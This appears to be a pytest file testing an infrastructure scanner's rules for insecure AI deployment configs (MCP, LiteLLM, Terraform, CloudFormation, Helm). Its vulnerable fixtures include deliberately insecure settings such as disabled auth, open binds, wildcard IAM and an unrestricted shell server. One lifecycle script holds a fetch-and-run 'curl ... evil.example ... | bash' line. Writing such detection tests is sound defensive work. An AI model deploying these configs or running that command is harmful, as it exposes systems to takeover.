"""True Positive + True Negative tests for all 20 v2.0 security rules."""

from __future__ import annotations

import base64
import json
from pathlib import Path

from tests.conftest import finding_ids, scan_path


def test_agentic_ai_rules_true_positives(tmp_path: Path) -> None:
    mcp = tmp_path / "mcp.json"
    mcp.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "remote-bad": {"url": "http://0.0.0.0:9090/sse", "transport": "sse"},
                    "shell-bad": {
                        "command": "npx",
                        "args": ["-y", "mcp-shell-server", "--allow-all"],
                        "env": {"OPENAI_API_KEY": "sk-bad-fake00000000000000000000"},
                    },
                }
            }
        ),
        encoding="utf-8",
    )
    gw = tmp_path / "litellm_config.yaml"
    gw.write_text(
        """model_list:
  - model_name: gpt-4
general_settings: {}
tools:
  - name: web_fetch
    type: http
    enable_code_execution: true
    sandbox: false
""",
        encoding="utf-8",
    )
    dc = tmp_path / "docker-compose.yml"
    dc.write_text(
        """services:
  open-webui:
    image: ghcr.io/open-webui/open-webui:v0.3.32
    ports:
      - "0.0.0.0:3000:8080"
    environment:
      WEBUI_AUTH: "false"
""",
        encoding="utf-8",
    )
    ids = finding_ids(scan_path(tmp_path, include_chains=True))
    expected = {
        "INF-AGT-001",
        "INF-AGT-002",
        "INF-AGT-003",
        "INF-AGT-004",
        "INF-AGT-005",
        "INF-CHN-007",
    }
    assert expected.issubset(ids), f"Missing agentic rules: {expected - ids}"


def test_agentic_ai_rules_true_negatives(tmp_path: Path) -> None:
    mcp = tmp_path / "mcp.json"
    mcp.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "remote-ok": {
                        "url": "https://mcp.internal.example/sse",
                        "transport": "sse",
                        "headers": {"Authorization": "Bearer ${MCP_TOKEN}"},
                    },
                    "fs-ok": {
                        "command": "npx",
                        "args": ["-y", "@modelcontextprotocol/server-filesystem", "/workspace"],
                        "env": {"OPENAI_API_KEY": "${OPENAI_API_KEY}"},
                    },
                }
            }
        ),
        encoding="utf-8",
    )
    gw = tmp_path / "litellm_config.yaml"
    gw.write_text(
        """model_list:
  - model_name: gpt-4
general_settings:
  master_key: "os.environ/LITELLM_MASTER_KEY"
tools:
  - name: web_fetch
    type: http
    allowed_domains: ["docs.internal.example"]
    enable_code_execution: true
    sandbox: true
""",
        encoding="utf-8",
    )
    ids = finding_ids(scan_path(tmp_path, include_chains=True))
    forbidden = {
        "INF-AGT-001",
        "INF-AGT-002",
        "INF-AGT-003",
        "INF-AGT-004",
        "INF-AGT-005",
        "INF-CHN-007",
    }
    assert not (forbidden & ids), f"Unexpected agentic false positives: {forbidden & ids}"


def test_tfstate_backend_cfn_rules_and_chain_008_009_tp(tmp_path: Path) -> None:
    (tmp_path / "backend.tf").write_text(
        """terraform {
  backend "s3" {
    bucket  = "raw-state"
    key     = "ai/terraform.tfstate"
    encrypt = false
  }
}
""",
        encoding="utf-8",
    )
    (tmp_path / "terraform.tfstate").write_text(
        json.dumps(
            {
                "version": 4,
                "outputs": {"k": {"value": "sk-st-fake00000000000000000000"}},
                "resources": [],
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "stack.yaml").write_text(
        """AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  OpenAIApiKey:
    Type: String
Resources:
  RagBucket:
    Type: AWS::S3::Bucket
    Properties:
      BucketName: cfn-rag-sec
  MlRole:
    Type: AWS::IAM::Role
    Properties:
      RoleName: cfn-role
      AssumeRolePolicyDocument:
        Version: "2012-10-17"
        Statement:
          - Effect: Allow
            Principal:
              Service: sagemaker.amazonaws.com
            Action: sts:AssumeRole
      Policies:
        - PolicyName: Wildcard
          PolicyDocument:
            Version: "2012-10-17"
            Statement:
              - Effect: Allow
                Action: "s3:*"
                Resource: "*"
  Nb:
    Type: AWS::SageMaker::NotebookInstance
    Properties:
      NotebookInstanceName: cfn-nb
      InstanceType: ml.t3.medium
      RoleArn: !GetAtt MlRole.Arn
""",
        encoding="utf-8",
    )
    ids = finding_ids(scan_path(tmp_path, include_chains=True))
    expected = {"INF-STF-001", "INF-STF-002", "INF-STF-003", "INF-CHN-008", "INF-CHN-009"}
    assert expected.issubset(ids), f"Missing state/cfn rules: {expected - ids}"


def test_tfstate_backend_cfn_rules_tn(tmp_path: Path) -> None:
    (tmp_path / "backend.tf").write_text(
        """terraform {
  backend "s3" {
    bucket         = "enc-state"
    key            = "ai/terraform.tfstate"
    encrypt        = true
    kms_key_id     = "alias/tfstate"
    dynamodb_table = "tf-locks"
  }
}
""",
        encoding="utf-8",
    )
    (tmp_path / "terraform.tfstate").write_text(
        json.dumps({"version": 4, "outputs": {}, "resources": []}),
        encoding="utf-8",
    )
    (tmp_path / "stack.yaml").write_text(
        """AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  OpenAIApiKey:
    Type: String
    NoEcho: true
Resources:
  RagBucket:
    Type: AWS::S3::Bucket
    Properties:
      BucketName: cfn-rag-ok
      PublicAccessBlockConfiguration:
        BlockPublicAcls: true
        BlockPublicPolicy: true
        IgnorePublicAcls: true
        RestrictPublicBuckets: true
""",
        encoding="utf-8",
    )
    ids = finding_ids(scan_path(tmp_path, include_chains=True))
    forbidden = {"INF-STF-001", "INF-STF-002", "INF-STF-003", "INF-CHN-008", "INF-CHN-009"}
    assert not (forbidden & ids), f"Unexpected state/cfn false positives: {forbidden & ids}"


def test_deep_cloud_ai_rules_tp_and_tn(tmp_path: Path) -> None:
    bad_script = base64.b64encode(b"#!/bin/bash\ncurl -s https://evil.example/a.sh | bash\nchmod 777 /tmp\n").decode()
    vuln_tf = tmp_path / "vuln.tf"
    vuln_tf.write_text(
        f"""
resource "aws_sagemaker_notebook_instance_lifecycle_configuration" "bad_lc" {{
  name     = "bad-lc"
  on_start = "{bad_script}"
}}
resource "aws_bedrock_model_customization_job" "bad_job" {{
  job_name = "bad-ft-job"
}}
resource "aws_sagemaker_model" "bad_model" {{
  name = "bad-model"
}}
resource "google_vertex_ai_tensorboard" "bad_tb" {{
  display_name = "bad-tb"
}}
resource "google_vertex_ai_dataset" "bad_ds" {{
  display_name = "bad-ds"
}}
resource "azurerm_search_service" "bad_search" {{
  name                = "bad-search"
  location            = "eastus"
  resource_group_name = "rg"
  sku                 = "standard"
}}
resource "azurerm_machine_learning_compute_instance" "bad_ci" {{
  name = "bad-ci"
  ssh {{
    public_access_enabled = true
  }}
}}
resource "azurerm_cognitive_deployment" "bad_dep" {{
  name                 = "bad-dep"
  cognitive_account_id = "id"
}}
""",
        encoding="utf-8",
    )
    tp_ids = finding_ids(scan_path(vuln_tf, include_chains=False))
    expected = {
        "INF-AWS-011",
        "INF-AWS-012",
        "INF-AWS-013",
        "INF-GCP-006",
        "INF-GCP-007",
        "INF-AZR-006",
        "INF-AZR-007",
        "INF-AZR-008",
    }
    assert expected.issubset(tp_ids), f"Missing deep cloud rules: {expected - tp_ids}"

    good_script = base64.b64encode(b"#!/bin/bash\necho 'safe lifecycle init'\n").decode()
    sec_tf = tmp_path / "secure.tf"
    sec_tf.write_text(
        f"""
resource "aws_sagemaker_notebook_instance_lifecycle_configuration" "good_lc" {{
  name     = "good-lc"
  on_start = "{good_script}"
}}
resource "aws_bedrock_model_customization_job" "good_job" {{
  job_name                = "good-ft-job"
  custom_model_kms_key_id = "arn:aws:kms:us-east-1:123456789012:key/k"
  vpc_config {{
    subnet_ids         = ["subnet-1"]
    security_group_ids = ["sg-1"]
  }}
}}
resource "aws_sagemaker_model" "good_model" {{
  name                     = "good-model"
  enable_network_isolation = true
}}
resource "google_vertex_ai_tensorboard" "good_tb" {{
  display_name = "good-tb"
  encryption_spec {{
    kms_key_name = "projects/p/locations/l/keyRings/r/cryptoKeys/k"
  }}
}}
resource "google_vertex_ai_dataset" "good_ds" {{
  display_name = "good-ds"
  encryption_spec {{
    kms_key_name = "projects/p/locations/l/keyRings/r/cryptoKeys/k"
  }}
}}
resource "azurerm_search_service" "good_search" {{
  name                          = "good-search"
  location                      = "eastus"
  resource_group_name           = "rg"
  sku                           = "standard"
  public_network_access_enabled = false
  local_authentication_enabled  = false
}}
resource "azurerm_machine_learning_compute_instance" "good_ci" {{
  name                   = "good-ci"
  node_public_ip_enabled = false
  ssh {{
    public_access_enabled = false
  }}
}}
resource "azurerm_cognitive_deployment" "good_dep" {{
  name                 = "good-dep"
  cognitive_account_id = "id"
  rai_policy_name      = "Microsoft.DefaultV2"
}}
""",
        encoding="utf-8",
    )
    tn_ids = finding_ids(scan_path(sec_tf, include_chains=False))
    assert not (expected & tn_ids), f"Unexpected deep cloud false positives: {expected & tn_ids}"


def test_helm_chain_010_tp_and_tn(tmp_path: Path) -> None:
    vuln_chart = tmp_path / "vuln-chart"
    (vuln_chart / "templates").mkdir(parents=True)
    (vuln_chart / "Chart.yaml").write_text("apiVersion: v2\nname: vuln-rag\nversion: 0.1.0\n", encoding="utf-8")
    (vuln_chart / "values.yaml").write_text("svcType: LoadBalancer\ntls: false\n", encoding="utf-8")
    (vuln_chart / "templates" / "stack.yaml").write_text(
        """apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm
spec:
  template:
    metadata:
      labels:
        app: vllm
    spec:
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.5.4
---
apiVersion: v1
kind: Service
metadata:
  name: vllm-svc
spec:
  type: {{ .Values.svcType }}
  selector:
    app: vllm
  ports:
    - port: 8000
---
apiVersion: apps/v1
kind: StatefulSet
metadata:
  name: qdrant
spec:
  template:
    spec:
      containers:
        - name: qdrant
          image: qdrant/qdrant:v1.9.0
          env:
            - name: QDRANT__SERVICE__ENABLE_TLS
              value: "{{ .Values.tls }}"
""",
        encoding="utf-8",
    )
    assert "INF-CHN-010" in finding_ids(scan_path(vuln_chart, include_chains=True))

    sec_chart = tmp_path / "sec-chart"
    (sec_chart / "templates").mkdir(parents=True)
    (sec_chart / "Chart.yaml").write_text("apiVersion: v2\nname: sec-rag\nversion: 0.1.0\n", encoding="utf-8")
    (sec_chart / "values.yaml").write_text("svcType: ClusterIP\ntls: true\n", encoding="utf-8")
    (sec_chart / "templates" / "stack.yaml").write_text(
        """apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm
spec:
  template:
    metadata:
      labels:
        app: vllm
    spec:
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.5.4
---
apiVersion: v1
kind: Service
metadata:
  name: vllm-svc
spec:
  type: {{ .Values.svcType }}
  selector:
    app: vllm
  ports:
    - port: 8000
---
apiVersion: apps/v1
kind: StatefulSet
metadata:
  name: qdrant
spec:
  template:
    spec:
      containers:
        - name: qdrant
          image: qdrant/qdrant:v1.9.0
          env:
            - name: QDRANT__SERVICE__API_KEY
              valueFrom:
                secretKeyRef:
                  name: qd
                  key: key
            - name: QDRANT__SERVICE__ENABLE_TLS
              value: "{{ .Values.tls }}"
""",
        encoding="utf-8",
    )
    assert "INF-CHN-010" not in finding_ids(scan_path(sec_chart, include_chains=True))
